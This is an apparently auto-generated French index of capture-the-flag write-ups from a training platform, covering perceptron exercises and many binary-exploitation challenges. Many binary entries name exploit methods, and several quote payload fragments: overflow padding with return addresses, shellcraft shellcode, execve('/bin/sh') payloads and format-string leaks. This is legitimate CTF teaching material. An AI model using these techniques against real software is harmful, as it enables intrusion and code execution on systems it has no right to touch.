# Corpus CyLab Academy — 521 write-ups (27/11/2026)

Source : https://github.com/Arnold-26/cylab-academy-writeups/ — 521 challenges résolus sur 525 (picoCTF 2019→2026, picoMini, AI Foundations I). Aucun flag ni secret conservé.

## Assistant or Agent? — artificial-intelligence #768
- Méthode : fiction interactive automatisee
- Technique : fiction interactive automatisee.
- Énoncé : > Return to Westbrook High in this playful AI ethics interactive fiction. > Learn when an AI assistant should advise, when an AI agent should act, and how > permissions, guardrails, and review checkpoints keep autonomous actions safe.

## Neuron Express 0 — artificial-intelligence #769
- Méthode : sondage exhaustif + brute force w,b
- Technique : sondage exhaustif + brute force w,b.
- Énoncé : > Probe a 1D perceptron over the network. Send it integers and watch whether the neuron fires or not. Use those responses to figure out the underlying weight and bias, then submit your guess with the `TEST` command to earn the flag.

## 770 — Neuron Express 2D-0 — artificial-intelligence #770
- Énoncé : « Sondez un perceptron 2D à travers le réseau. Envoyez-lui des paires d'entiers (x, y) et observez si le neurone s'active ou non. Utilisez ces réponses pour retrouver les poids et le biais entiers sous-jacents, puis soumettez votre estimation avec la commande TEST pour gagner le flag. »
  - `Connexion : `nc aureolin-pixie.cylabacademy.net <port>`. Les bornes d'entrée sont affichées à`

## Neuron Meet 0 — artificial-intelligence #771
- Méthode : bissection du seuil + sequence ASCII
- Énoncé : > Probe a 1D perceptron over the network. Send it numbers and watch whether the neuron fires or not. Use those responses to figure out the decision boundary, then line up the last eight outputs to read the ASCII for `p` (`01110000`) and you'll earn the flag.

## 772 — Neuron Meet 2D-0 — artificial-intelligence #772
- Énoncé : « Sondez un perceptron 2D à travers le réseau. Envoyez-lui des paires de nombres (x, y) et observez si le neurone s'active. Utilisez ces réponses pour retrouver la frontière de décision, puis alignez les **huit dernières sorties** sur l'ASCII de `p` (01110000) pour gagner le flag. »
  - `Connexion : `nc aureolin-pixie.cylabacademy.net <port>`, bornes d'entrée affichées à la connexion.`

## Perceptron Play 1D Alpha — artificial-intelligence #773
- Méthode : separateur x>=1
- Technique : separateur x>=1.
- Énoncé : > Play with the weight and bias of a 1D perceptron on a number line. Adjust the parameters until every labeled point is classified correctly and you will earn the flag.

## Perceptron Play Alpha — artificial-intelligence #774
- Méthode : reglage manuel w1/w2/b
- Technique : reglage manuel w1/w2/b.
- Énoncé : > Play with the weights and bias of a 2D perceptron while watching an ASCII plot update in real time. Tune the parameters so that the decision boundary separates all of the labeled points and you will earn the flag.

## Perceptron Play Naught — artificial-intelligence #775
- Méthode : separateur y>0
- Technique : separateur y>0.
- Énoncé : > The points would be inseparable in just the x-dimension, but each point now has a new y-value so the set becomes linearly separable in 2D. Watch the ASCII plot update in real time as you tweak the perceptron weights and bias. Separate the labeled points with a single line to earn the flag.

## challenge 776 — artificial-intelligence #776
- Méthode : learning rate 0.2
- Technique : learning rate 0.2.
- Énoncé : > Watch a perceptron learn in real time on 3-bit parity data using the classic > update rule: only misclassified points trigger updates, with no weight decay. > This challenge extends the same idea into 3 dimensions, and the frontend renders > the points in 3D space. Because parity is not linearly s

## Perceptron Train Classic 0 — artificial-intelligence #777
- Méthode : reglage du learning rate jusqu'a 100%
- Technique : reglage du learning rate jusqu'a 100%.
- Énoncé : > Watch a perceptron learn in real time using the classic update rule: only > misclassified points trigger updates, with no weight decay. This dataset is > intentionally gentle, so many learning rates still converge quickly. Dial in a > rate, trigger a run, and the interface will animate each step u

## challenge 778 — artificial-intelligence #778
- Méthode : learning rate 0.3
- Technique : learning rate 0.3.
- Énoncé : > Watch a perceptron learn in real time using the classic update rule: only > misclassified points trigger updates, with no weight decay. In this variant you > must find `5` successful learning rates (each reaching 100% accuracy) before the > flag is revealed. Dial in a rate, trigger a run, and the 

## Perceptron Train Classic 2 Alpha — artificial-intelligence #779
- Méthode : learning rate 0.26
- Technique : learning rate 0.26.
- Énoncé : > Watch a perceptron learn in real time using the classic update rule: only > misclassified points trigger updates, with no weight decay. In this variant you > must find `5` successful learning rates (each reaching 100% accuracy) before the > flag is revealed. The dataset is still linearly separable

## challenge 780 — artificial-intelligence #780
- Méthode : learning rate 0.2
- Technique : learning rate 0.2.
- Énoncé : > Watch a perceptron learn in real time on a "hole in the middle" pattern: > positive points surround one negative center point. The classic perceptron > update rule still applies (only misclassified points trigger updates, with no > weight decay), but this shape is not linearly separable by a singl

## challenge 781 — artificial-intelligence #781
- Méthode : learning rate 0.02
- Technique : learning rate 0.02.
- Énoncé : > Watch a perceptron learn in real time on XNOR data using the classic update rule: > only misclassified points trigger updates, with no weight decay. Because XNOR is > not linearly separable, a single perceptron cannot hit 100% accuracy. Reach > `75%` accuracy to prove you understand the limitation

## challenge 782 — artificial-intelligence #782
- Méthode : learning rate 0.02
- Technique : learning rate 0.02.
- Énoncé : > Watch a perceptron learn in real time on XOR data using the classic update rule: > only misclassified points trigger updates, with no weight decay. Because XOR is > not linearly separable, a single perceptron cannot hit 100% accuracy. Reach > `75%` accuracy to prove you understand the limitation a
  - `> Watch a perceptron learn in real time on XOR data using the classic update rule:`
  - `> only misclassified points trigger updates, with no weight decay. Because XOR is`

## Trust But Verify — artificial-intelligence #783
- Méthode : fiction interactive automatisee
- Technique : fiction interactive automatisee.
- Énoncé : > Play through an AI ethics interactive fiction where confident AI outputs can be > wrong, subtly wrong, or almost-right. Verify claims, code, and citations to > learn practical habits for safe AI-assisted work.

## Stonks — binary-exploitation #105
- Méthode : format string leak
- Énoncé : > I decided to try something noone else has before. I made a bot to automatically trade stonks for me using AI and machine learning. I wouldn't believe you if you told me it's unsecure!
  - `L'option 1 demande un « API token » qui est passé directement à `printf`. En envoyant `%x.` répétés, on lit la pile et on reconstruit le flag octet par octet.`

## Binary Gauntlet 1 — binary-exploitation #126
- Méthode : shellcode sur pile executable, adresse fuitee par printf("%p")
- Énoncé : > nc chatelaine.cylabacademy.net <port>
  - `> nc chatelaine.cylabacademy.net <port>`

## Binary Gauntlet 3 — binary-exploitation #133
- Méthode : ret2one_gadget : format string pour fuiter libc, strcpy interdit une chaîne ROP
- Énoncé : > nc xebec.cylabacademy.net <port>
  - `> nc xebec.cylabacademy.net <port>`

## 135 / 168 / 178 — trio V8 (Download Horsepower, Kit Engine, Turboflan) — pwn — binary-exploitation #135
- Énoncé : > Gotta go fast
  - `- [ir0nstone/cybersec-notes](https://github.com/ir0nstone/cybersec-notes) — analyse + exploit.`
  - `Payload `execve("/bin/sh","-c","cat flag.txt /flag.txt /flag")`. Le plus simple et le plus`
  - `du wasm. Exploit exd0tpy verbatim.`
  - `→ wasm RWX. Exploit exd0tpy verbatim (pas besoin de `--allow-natives-syntax`).`
  - ``_z_v8_kit_build.py` (générateur d'exploit Kit Engine à partir du shellcode).`
  - `- Les ports d'instance expirent vite : relancer avec `python _z_start2.py <id>` avant de connecter.`
  - `- `d8` pèse 150-200 Mo à ~100 Ko/s : inutile de le télécharger, l'exploit part directement au`

## What's your input? — binary-exploitation #138
- Méthode : injection Python 2 input()
- Énoncé : > We'd like to get your input on a couple things. Think you can answer my questions correctly?
  - `Méthode : **injection Python 2 input()**.`

## Binary Gauntlet 2 — binary-exploitation #143
- Méthode : format string pour fuiter la pile + shellcode sur pile RWE (pas de %p fourni)
- Énoncé : > nc chatelaine.cylabacademy.net <port>
  - `> nc chatelaine.cylabacademy.net <port>`

## 146 — Cache Me Outside (heapedit) — Binary Exploitation — binary-exploitation #146
- Énoncé : > While being super relevant with my meme references, I wrote a program to see how much you understand heap allocations.
  - `**Cible :** `nc chatelaine.cylabacademy.net <port>` (instance CyLab, libc fournie = glibc 2.29)`
  - ``ptrace_scope=1` interdit l'attach → on fait **lancer par gdb**. Le binaire n'utilise pas`
  - `gdb -q -batch -nx -x w29.gdb ./hedit29 < in.txt # break *0x400a43`

## 164 — Stonk Market — Binary Exploitation — binary-exploitation #164
- Énoncé : > I've learned my lesson, no more reading my API key into memory. Now there's no useful information you can leak!
  - `**Cible :** instance CyLab (`nc <host> <port>`), binaire `vuln` + `vuln.c` fournis.`
  - ``printf(user_buf)` (format string) est la seule faille, et il faut du **RCE** :`
  - `de la pile de `buy_stonks`. Mesure (gdb en local + sondes `%c`×k`%p` en remote) :`
  - ``%hhn` devient `0x7fff00602018` → SIGSEGV (constaté à r13 dans gdb). Il faut **`%ln`** pour la`
  - `Le payload ci-dessus n'utilise que du séquentiel.`
  - `3. **Le shell démarre mais ne lit rien** si on pipeline la commande : `scanf` à un buffer stdio de`
  - `Le flux de sortie de l'instance est lent (~12-25 Ko/s) et meurt vers 250-500 s : le payload exige`
  - ``_z_164_shell.py` → instance + exploit + commande envoyée à la détection de`
  - `$ python _z_164_shell.py`
  - `Autres scripts : `_z_164_exploit.py` (même payload, validé **en local** d'abord),`

## Binary Gauntlet 0 — binary-exploitation #167
- Méthode : buffer overflow -> SIGSEGV handler
- Énoncé : > This series of problems has to do with binary protections and how they affect exploiting a very simple program. How far can you make it in the gauntlet? The flag for this challenge does not include the standard `<REDACTED>` wrapper.
  - `Méthode : **buffer overflow -> SIGSEGV handler**.`

## 168 — Kit Engine — binary-exploitation #168
- Énoncé : Trois artefacts : un binaire `d8` (le shell JavaScript de V8), une archive `source.tar.gz` qui contient le patch appliqué au moteur, et le `server.py` qui monte le service.
  - `from pwn import *`
  - `p.sendlineafter(b'5k:', str(len(exploit)).encode())`
  - `p.sendlineafter(b'please!!\n', exploit)`

## 172 — The Office — Binary Exploitation — binary-exploitation #172
- Énoncé : > I'm tired of having to secure my data on the heap, so I decided to implement my own version of malloc with canaries. It's 10x more secure and only 100x slower!
  - `**Cible :** `nc chatelaine.cylabacademy.net <port>`, binaire `the_office` (ELF 32 bits, strippé,`
  - `Menu : `1` add employee / `2` remove / `3` list / `4` get access token.`
  - `**2) Overflow du téléphone** : on supprime B (slot 0) et on le recrée en D. Le `scanf("%s")` du`
  - `coupe le payload en deux et l'exploit casse. Le script teste et **relance une connexion**.`

## 178 — Turboflan — binary-exploitation #178
- Énoncé : Le challenge livre un build de V8 (`d8`) accompagné du patch `turboflan.diff`. Le service exécute le script JavaScript qu'on lui envoie dans ce `d8` et renvoie la sortie. L'objectif est d'exploiter la vulnérabilité introduite par le patch pour lire `flag.txt`.

## Here's a LIBC — binary-exploitation #179
- Méthode : ret2libc en 2 étapes (leak puts)
- Énoncé : > I am once again asking for you to pwn this binary
  - `> I am once again asking for you to pwn this binary`

## 181 — Bizz Fuzz — Binary Exploitation — binary-exploitation #181
- Énoncé : > FizzBuzz was too easy, so I made something a little bit harder... There's a buffer overflow in this problem, good luck finding it!
  - `> FizzBuzz was too easy, so I made something a little bit harder... There's a buffer overflow in this problem, good luck finding it!`
  - `**Cible :** `nc xebec.cylabacademy.net <port>` — binaire `vuln`, ELF **i386**, non-PIE, 1 107 344 o, strippé.`
  - ``\n` laissé par le `scanf` précédent — sans lui, `fgets` lit une ligne vide et l'overflow est perdu).`
  - `Vérification : trace gdb `b *0x8049261` → les 102 `play` attendus **collent exactement**,`

## filtered-shellcode — binary-exploitation #184
- Méthode : shellcode 32 bits en instructions de 2 octets, filtre i%4 insere des NOP
- Énoncé : > nc xebec.cylabacademy.net <port>
  - `> nc xebec.cylabacademy.net <port>`

## Unsubscriptions Are Free — binary-exploitation #187
- Méthode : use-after-free : free(user) sans NULL puis reallocation du même chunk
- Énoncé : > nc xebec.cylabacademy.net <port>
  - `> nc xebec.cylabacademy.net <port>`

## SaaS — binary-exploitation #213
- Méthode : shellcode : le flag est dans un global .bss, mmap RWX + seccomp autorisant seulement write(1,...)
- Énoncé : > fichiers picoMini (endpoints de l'instance)

## lockdown-horses — binary-exploitation #214
- Méthode : format string avec seccomp : pas de shell possible, il faut lire le flag par la primitive offerte
- Énoncé : > fichiers picoMini (endpoints de l'instance)

## fermat-strings — binary-exploitation #215
- Méthode : format string : atoi(A) passe le garde-fou mais A est reinjecte dans printf(buffer)
- Énoncé : > fichiers picoMini (endpoints de l'instance)
  - `Méthode : **format string : atoi(A) passe le garde-fou mais A est reinjecte dans printf(buffer)**.`

## clutter-overflow — binary-exploitation #216
- Méthode : buffer overflow -> variable = 0xdeadbeef
- Énoncé : > Clutter, clutter everywhere and not a byte to use. > nc mars.cylabacademy.net 31890
  - `> nc mars.cylabacademy.net 31890`
  - `Méthode : **buffer overflow -> variable = 0xdeadbeef**.`

## homework — binary-exploitation #217
- Méthode : befunge oob
- Énoncé : > time to do some homework! (Befunge-93 as a service)
  - `caractères maximum**. Impossible d'unroller l'exploit, il faut une vraie boucle.`

## vr-school — binary-exploitation #218
- Méthode : exploitation binaire du binaire picoMini (source + Dockerfile fournis)
- Énoncé : > fichiers picoMini (endpoints de l'instance)

## basic-file-exploit — binary-exploitation #252
- Méthode : entrée 0 -> puts(flag)
- Énoncé : > The program provided allows you to write to a file and read what you wrote from > it. Try playing around with it and see if you can break it! > > The program's source code with the flag redacted can be downloaded > [here](https://challenge-files.cylabacademy.net/library/add89b97f2c2e70a5d04c1c5b1b

## buffer overflow 0 — binary-exploitation #257
- Méthode : strcpy overflow -> SIGSEGV
- Énoncé : > Let's start off simple, can you overflow the correct buffer? The program is > available [here](https://challenge-files.cylabacademy.net/library/ec051fa8f6f038c69b302cb5d328ee981142c18c6d02943b7ff60108dc21876d/vuln). You can view source > [here](https://challenge-files.cylabacademy.net/library/ec05
  - `> Let's start off simple, can you overflow the correct buffer? The program is`
  - `Méthode : **strcpy overflow -> SIGSEGV**.`

## buffer overflow 1 — binary-exploitation #258
- Méthode : ret2win 32-bit
- Énoncé : > Control the return address

## buffer overflow 2 — binary-exploitation #259
- Méthode : ret2win avec arguments
- Énoncé : > Control the return address and arguments

## buffer overflow 3 — binary-exploitation #260
- Méthode : brute force du canary octet par octet + return-to-win
- Énoncé : > nc xebec.cylabacademy.net <port>
  - `> nc xebec.cylabacademy.net <port>`

## CVE-XXXX-XXXX — binary-exploitation #262
- Méthode : recherche CVE connue
- Énoncé : > Enter the CVE of the vulnerability as the flag with the correct flag format: > > `<REDACTED>` replacing XXXX-XXXXX with the numbers for the > matching vulnerability. > The CVE we're looking for is the first recorded remote code execution (RCE) > vulnerability in 2021 in the Windows Print Spooler S
  - `> The CVE we're looking for is the first recorded remote code execution (RCE)`
  - `La première RCE de 2021 dans le spouleur d'impression Windows est **PrintNightmare**, CVE-2021-34527.`
  - `<REDACTED>`

## flag leak — binary-exploitation #269
- Méthode : format string leak (%20$s)
- Énoncé : > Story telling class 1/2

## function overwrite — binary-exploitation #272
- Méthode : indice négatif dans fun[num1] -> ecrasement du pointeur check, delta -310
- Énoncé : > vuln + vuln.c (source fournie) + service nc
  - `> vuln + vuln.c (source fournie) + service nc`

## ropfu — binary-exploitation #292
- Méthode : ROP 32 bits statique : read(/bin/sh) puis execve via int 0x80
- Énoncé : > nc xebec.cylabacademy.net <port>
  - `> nc xebec.cylabacademy.net <port>`

## RPS — binary-exploitation #293
- Méthode : strstr au lieu d'égalité
- Énoncé : > Here's a program that plays rock, paper, scissors against you. I hear something > good happens if you win 5 times in a row. > > The program's source code with the flag redacted can be downloaded > [here](https://challenge-files.cylabacademy.net/library/9a6c5e5d06c4bcd8addf5e86a38a2911ba3a6c8ba4f50

## 302 — solfire (Solana / eBPF) — binary-exploitation #302
- Énoncé : > What is debt? A perversion of a promise? > > Surely one has to [pay one's debts](https://web.archive.org/web/20221207162228/https://osec.io/blog/tutorials/2022-03-14-solana-security-intro/).
  - `Les dépôts sont indexés sur 0x10 octets, le buffer fait `0x280 * 0x10 = 0x2800` : l'index `0x280``
  - `parameter_bytes)`) mappe **tout le buffer d'entrées comme UNE seule région** `MM_INPUT_START`.`
  - `qui suit dans le buffer sérialisé (`rent_epoch`, puis les champs du compte suivant…), et non une`
  - `D'où l'exploit : **créer nous-mêmes** le compte `ledger` avec **0 octet** de données et`
  - `**a) Un linker BPF maison** — `_z_302\mklink.py` (~300 lignes de Python). Prend l'objet`
  - `(`sol_log_`, `sol_log_64_`, `sol_invoke_signed_c`) — c'est le loader qui écrit le hash ;`
  - `**base58 + `find_program_address` en Python pur** (décompression ed25519 : `x² = (y²-1)/(dy²+1)``
  - `python _z_start2.py 302 # -> nc <host> <port>`
  - `python client.py --host <host> --port <port> --mode 0 --amount 0x10000 --index 0x280`

## stack cache — binary-exploitation #306
- Méthode : ret2win + UnderConstruction : le flag reste sur la pile et fuit via les %p non initialises
- Énoncé : > nc chatelaine.cylabacademy.net <port>
  - `> nc chatelaine.cylabacademy.net <port>`

## 317 — wine — Binary Exploitation — binary-exploitation #317
- Énoncé : > Challenge best paired with wine.
  - `**Cible :** `nc chatelaine.cylabacademy.net <port>` (picoCTF 2022 « wine », un **PE32 i386**`
  - `4015aa: lea -0x88(%ebp),%eax <-- buffer a ebp-0x88`
  - `payload = b"A"*140 + p32(0x40151c)`
  - `$ python _z_317_pwn.py chatelaine.cylabacademy.net <port>`

## x-sixty-what — binary-exploitation #319
- Méthode : ret2win x64 (offset 72)
- Énoncé : > Overflow x64 code
  - `> Overflow x64 code`

## babygame01 — binary-exploitation #345
- Méthode : écriture hors-limites sur l'octet 'has flag' adjacent à la carte
- Énoncé : > nc chatelaine.cylabacademy.net <port>
  - `> nc chatelaine.cylabacademy.net <port>`

## 346 — babygame02 — Binary Exploitation — binary-exploitation #346
- Énoncé : > Break the game and get the flag.
  - `**Cible :** `nc <host> <port>`, binaire `_z_bg2` (ELF 32 bits, **non strippé**, non-PIE).`
  - `Le service est derrière un **PTY en mode canonique avec écho**. Envoyé **d'un bloc**, le payload est`

## hijacking — binary-exploitation #352
- Méthode : Python library hijacking : module base64 malveillant importe par un script sudo root
- Énoncé : > ssh academy@chatelaine.cylabacademy.net -p <port>
  - `> ssh academy@chatelaine.cylabacademy.net -p <port>`
  - `Méthode : **Python library hijacking : module base64 malveillant importe par un script sudo root**.`

## 353 — Horsetrack — Binary Exploitation — binary-exploitation #353
- Énoncé : > I'm starting to write a game about horse racing, would you mind testing it out? > Maybe you can find some of my easter eggs... Hopefully it's a heap of fun!
  - `**Cible :** `nc <host> <port>`, binaire + glibc **2.33** fournis (tcache **safe-linking**).`
  - `éviter les octets spéciaux du pty dans le payload (`0x03 0x04 0x0a 0x0d 0x11 0x13 0x15 0x16 0x1a`
  - `(~8 % des cas ; l'exploit échoue vite sur ce test). L'analyse du leak a aussi besoin que le token`

## 380 — tic-tac — binary-exploitation #380
- Énoncé : « Quelqu'un a créé un programme pour lire des fichiers texte ; nous pensons qu'il lit les fichiers avec les privilèges de root, mais apparemment il n'accepte que les fichiers appartenant à l'utilisateur qui l'exécute. »
  - `Accès : `ssh -p <port> ctf-player@saturn.picoctf.net` (mot de passe fourni par l'instance), puis exécution du binaire `txtreader`.`
  - `gcc -O2 rename.c -o rename`

## two-sum — binary-exploitation #382
- Méthode : integer overflow
- Énoncé : > Can you solve this?
  - `Méthode : **integer overflow**.`
  - `L'inegalite `n1 > n1 + n2` devient vraie en provoquant un **overflow d'entier** : avec `n1 = 2147483647` (INT_MAX) et `n2 = 1`, la somme deborde et devient negative.`

## VNE — binary-exploitation #387
- Méthode : injection de commande dans la variable d'environnement SECRET_DIR
- Énoncé : > ssh ctf-player@xebec.cylabacademy.net -p <port>
  - `> ssh ctf-player@xebec.cylabacademy.net -p <port>`
  - `Méthode : **injection de commande dans la variable d'environnement SECRET_DIR**.`

## Local Target — binary-exploitation #399
- Méthode : overflow de variable locale
- Énoncé : > Smash the stack
  - `Méthode : **overflow de variable locale**.`

## Picker IV — binary-exploitation #403
- Méthode : saut à une adresse arbitraire
- Énoncé : > Can you figure out how this program works to get the flag?

## format string 0 — binary-exploitation #433
- Méthode : format string -> SIGSEGV -> handler
- Technique : format string -> SIGSEGV -> handler.
- Énoncé : > Can you use your knowledge of format strings to make the customers happy? > > Download the binary [here](https://challenge-files.cylabacademy.net/library/c438bef003f1d2a7215ff62a09578109fd7fb540091a779944a8b47461e3fae6/format-string-0). > > Download the source [here](https://challenge-files.cylaba
  - `> Can you use your knowledge of format strings to make the customers happy?`

## 434 — format string 1 — binary-exploitation #434
- Énoncé : « Patrick et Bob l'éponge étaient contents de vos commandes, mais maintenant ils sont curieux du menu secret. Trouvez-le, et au passage, peut-être trouverez-vous autre chose d'intéressant ! »
  - `Un binaire `format-string-1`, son source et une instance `nc mimas.picoctf.net <port>`.`
  - `echo $(python3 -c 'print("1:%lx.2:%lx.3:%lx.4:%lx.5:%lx.6:%lx.7:%lx.8:%lx.9:%lx.10:%lx.11:%lx.12:%lx.13:%lx.14:%lx.15:%lx.16:%lx")') | ./format-string-1`
  - `echo 7b4654436f636970 | xxd -r -p | rev`
  - `from pwn import *`
  - `- **Mauvais offset** : l'index change avec la taille du buffer d'entrée ; on balaie avec le dump numéroté.`
  - `- **`scanf("%1024s")`** : l'entrée s'arrête au premier blanc ; un payload avec des espaces est tronqué.`

## heap 2 — binary-exploitation #435
- Méthode : debordement de tas : ecrasement d'un pointeur de fonction sur le tas
- Énoncé : > nc chatelaine.cylabacademy.net <port>
  - `> nc chatelaine.cylabacademy.net <port>`

## heap 0 — binary-exploitation #438
- Méthode : heap overflow
- Énoncé : > Are overflows just a stack concern? > > Download the binary [here](https://challenge-files.cylabacademy.net/library/9950bcb42be73331fd426d1c2f468b4c508311cc65f60e42c64b2aa09f42d338/chall). > > Download the source [here](https://challenge-files.cylabacademy.net/library/9950bcb42be73331fd426d1c2f468
  - `Méthode : **heap overflow**.`

## heap 1 — binary-exploitation #439
- Méthode : heap overflow cible
- Énoncé : > Can you control your overflow? > > Download the binary [here](https://challenge-files.cylabacademy.net/library/ac10e59e94c8db209e9c7f56c48da5c5f803c636bf617467cacc2ebc740a4e09/chall). > > Download the source [here](https://challenge-files.cylabacademy.net/library/ac10e59e94c8db209e9c7f56c48da5c5f8
  - `> Can you control your overflow?`
  - `Méthode : **heap overflow cible**.`

## heap 3 — binary-exploitation #440
- Méthode : use-after-free : free(x) sans remise a NULL + reallocation du même chunk
- Énoncé : > nc xebec.cylabacademy.net <port>
  - `> nc xebec.cylabacademy.net <port>`

## 441 — high frequency troubles (pwn, glibc 2.35) — binary-exploitation #441
- Énoncé : > Download the binary [here](https://challenge-files.cylabacademy.net/library/0c69bab74c7a82ad0482ead92e2711ccc51099f89dd16feab1f3afc834d9dfc0/hft). > > Download the source [here](https://challenge-files.cylabacademy.net/library/0c69bab74c7a82ad0482ead92e2711ccc51099f89dd16feab1f3afc834d9dfc0/main.c
  - `**Exploit : `_z_441\_z_441_hft.py`** (local et `REMOTE`).`
  - `timeout 200 python3 -u _z_441_hft.py REMOTE < /dev/null"`
  - `gets(&pkt->data); // gets(pkt+8) -> overflow non borné`
  - `Un payload de `0x316e0` octets non nuls + `p64(fake_tcache)` atteint exactement`
  - `Chaîne validée en gdb (backtrace exacte) ; au moment de l'appel :`
  - `2. **L'ECHO meurt sur le NUL de `gets`** : payload de mode = 6 octets, jamais 8.`

## 446 — babygame03 (picoCTF 2024) — RESOLU — binary-exploitation #446
- Énoncé : > Break the game and get the flag. > > Welcome to BabyGame 03! Navigate around the map and see what you can find! Be careful, you don't have many moves. There are obstacles that instantly end the game on collision. > The game is available to download [here](https://challenge-files.cylabacademy.net/l
  - `Instance : `python _z_start2.py 446` -> `nc <host> <port>` (elle expire vite).`
  - `+ b'd'*13+b'w'*6+b'a'*10+b's' # R2 -83 : 3->4`

## format string 2 — binary-exploitation #448
- Méthode : format string write (%hn)
- Énoncé : > This program is not impressed by cheap parlor tricks like reading arbitrary > data off the stack. To impress this program you must *change* data in its > memory! > > Download the binary [here](https://challenge-files.cylabacademy.net/library/a58230022a99b157fb085fcd13a3b973d01c3558db025b2c71c00497

## format string 3 — binary-exploitation #449
- Méthode : GOT overwrite puts -> system

## Echo Valley — binary-exploitation #485
- Méthode : format string write-what-where sur l'adresse de retour
- Énoncé : > The echo valley is a simple function that echoes back > whatever you say to it. > > But how do you make it respond with something more interesting, like a flag? > > Download the source: [valley.c](https://challenge-files.cylabacademy.net/library/55393005d5fe0706e1fc0a29fe7cf9ad7aef88e772bde40ce729

## 486 — handoff — binary-exploitation #486
- Énoncé : Un binaire `handoff`, son source (`handoff.c`) et une instance `nc <serveur> <port>`. Le programme est un petit menu de messagerie : ajouter un destinataire, lui envoyer un message, quitter avec un formulaire de feedback.
  - `Après chaque `fgets`, **`$rax` pointe sur le tampon cible** (`entries[i].name`, `entries[i].msg`, ou `feedback`), parce que `fgets` renvoie son buffer. Deux gadgets suffisent :`
  - `add rdi, (64 - 9) # "/bin/sh" placé en fin de buffer`
  - `xor rsi, rsi`
  - `xor rdx, rdx`
  - ``$rax` vaut l'adresse du buffer de message ; `add rdi, (64 - 9)` place le pointeur sur la chaîne `"/bin/sh"` qu'on écrit à la fin du buffer de 64 octets.`
  - `payload = b'\xeb\x06' + b'\x90'*6 # jmp court vers total_entries`
  - `payload += asm("sub rax, 0x2CC; jmp rax", arch='amd64')`
  - `payload += b'A'*4 + p64(0x40116c) # padding + adresse de retour`
  - `- **Shellcode trop long** : le buffer de message fait 64 octets, le shellcode et `"/bin/sh"` doivent y tenir ensemble.`

## hash-only-1 — binary-exploitation #487
- Méthode : PATH hijack sur un binaire setuid qui appelle md5sum
- Énoncé : > ssh ctf-player@chatelaine.cylabacademy.net -p <port>
  - `> ssh ctf-player@chatelaine.cylabacademy.net -p <port>`

## hash-only-2 — binary-exploitation #489
- Méthode : contournement de rbash par invocation explicite de bash + PATH hijack
- Énoncé : > ssh ctf-player@chatelaine.cylabacademy.net -p <port>
  - `> ssh ctf-player@chatelaine.cylabacademy.net -p <port>`

## PIE TIME — binary-exploitation #490
- Méthode : contournement PIE par offset
- Énoncé : > Can you try to get the flag? Beware we have PIE!

## PIE TIME 2 — binary-exploitation #491
- Méthode : fuite PIE par format string + saut arbitraire
- Énoncé : > nc xebec.cylabacademy.net <port>
  - `> nc xebec.cylabacademy.net <port>`

## seed-sPRiNG — binary-exploitation #50
- Méthode : graine srand(time(0)) previsible -> 30 valeurs devinees
- Énoncé : > nc chatelaine.cylabacademy.net 44519
  - `> nc chatelaine.cylabacademy.net 44519`

## Input Injection 1 — binary-exploitation #525
- Méthode : stack overflow : ecrasement du buffer de commande passe a system()
- Énoncé : > nc chatelaine.cylabacademy.net <port>
  - `> nc chatelaine.cylabacademy.net <port>`
  - `Méthode : **stack overflow : ecrasement du buffer de commande passe a system()**.`

## command injection — binary-exploitation #526
- Méthode : heap overflow vers system()
- Énoncé : > This program greets you and then runs a command. But can you take control of what command it executes?
  - `Méthode : **heap overflow vers system()**.`

## sice_cream — binary-exploitation #55
- Énoncé : > Just pwn the program and get the flag!
  - `> Just pwn the program and get the flag!`
  - `Le seul bug qui bloquait la session précédente : le payload `pay0` (qui forge la taille`
  - `(`mov rax,[rdi+0xe8]; ror rax,0x11; xor rax,fs:0x30`) — rétro-portage 2.24 du *pointer guard*.`
  - `python _z_start2.py 55 # -> nc chatelaine.cylabacademy.net <port>`
  - `OVF=g0 LOG=info python3 _z_sc55_fso.py remote chatelaine.cylabacademy.net <port>`

## 727 — Quizploit — binary-exploitation #727
- Énoncé : « Let's play! It's all the quiz. »
  - `un exploit.`
  - `char buffer[0x15]; /* 21 octets */`
  - `fgets(buffer, 0x90, stdin); /* jusqu'à 143 octets lus */`
  - `- `buffer` fait `0x15` octets, `fgets` en lit jusqu'à `0x90` : **débordement de tampon sur la pile**,`
  - `objdump -d vuln | grep '<win>'`
  - `python3 -c "from pwn import *; e=ELF('./vuln'); print(hex(e.sym['win']))"`
  - `- `objdump`/`nm`/pwntools donnent l'adresse de `win`, à fournir en hexadécimal.`
  - `nc <HOST> <PORT>`
  - ``fgets(buffer, 0x90, stdin)` lit au plus `n-1` caractères : le paramètre `n` borne la **lecture**, il`
  - `cohérence — `buffer` et `0x90` sont deux valeurs indépendantes, et `fgets` reçoit un pointeur sans`

## offset-cycle — binary-exploitation #733
- Méthode : ret2win avec offset variable
- Énoncé : > It's a race against time. Solve the binary exploit ASAP.
  - `> It's a race against time. Solve the binary exploit ASAP.`

## Echo Escape 2 — binary-exploitation #736
- Méthode : fgets overflow (offset 44)
  - `Méthode : **fgets overflow (offset 44)**.`

## 738 — offset-cycleV2 — binary-exploitation #738
- Énoncé : « It's a race against time. Solve the binary exploit ASAP. »
  - `« It's a race against time. Solve the binary exploit ASAP. »`
  - `payload = [padding] + [adresse de "jmp rsp"] + [shellcode]`
  - `shellcode est **juste là**, dans le buffer.`
  - `déterminer l'offset entre le début du buffer et l'adresse de retour — ce que `checksec` ne dit pas —`
  - `ci-dessus), soit un **canary prévisible** dérivé du début du flag (`pico`), et le payload devient`
  - `objdump -d vuln | grep -E 'call.*(gets|fgets|scanf|read)'`
  - `from pwn import *`
  - `payload = b'A' * offset + p64(jmp_rsp) + asm(shellcraft.sh())`
  - `p.sendline(payload)`
  - `payload = b'A' * offset_to_canary`

## tea-cash — binary-exploitation #746
- Méthode : traversee de la tcache free list (LIFO) + chunks contigus
- Énoncé : > nc chatelaine.cylabacademy.net <port>
  - `> nc chatelaine.cylabacademy.net <port>`

## zero_to_hero — binary-exploitation #75
- Méthode : heap off-by-null tcache double free
- Énoncé : > A heap menu challenge on glibc 2.29. Add and remove power-up strings; the binary leaks a libc address at startup and hides a win function.
  - `> A heap menu challenge on glibc 2.29. Add and remove power-up strings; the binary leaks a libc address at startup and hides a win function.`
  - `1. **Leak libc** : l'adresse imprimée est `libc_base + 0x52fd0`. `objdump -T libc.so.6` montre`
  - `trouve rien et le free passe. Vérifié à la dumps gdb :`

## Echo Escape 1 — binary-exploitation #755
- Méthode : read() overflow (offset 40)
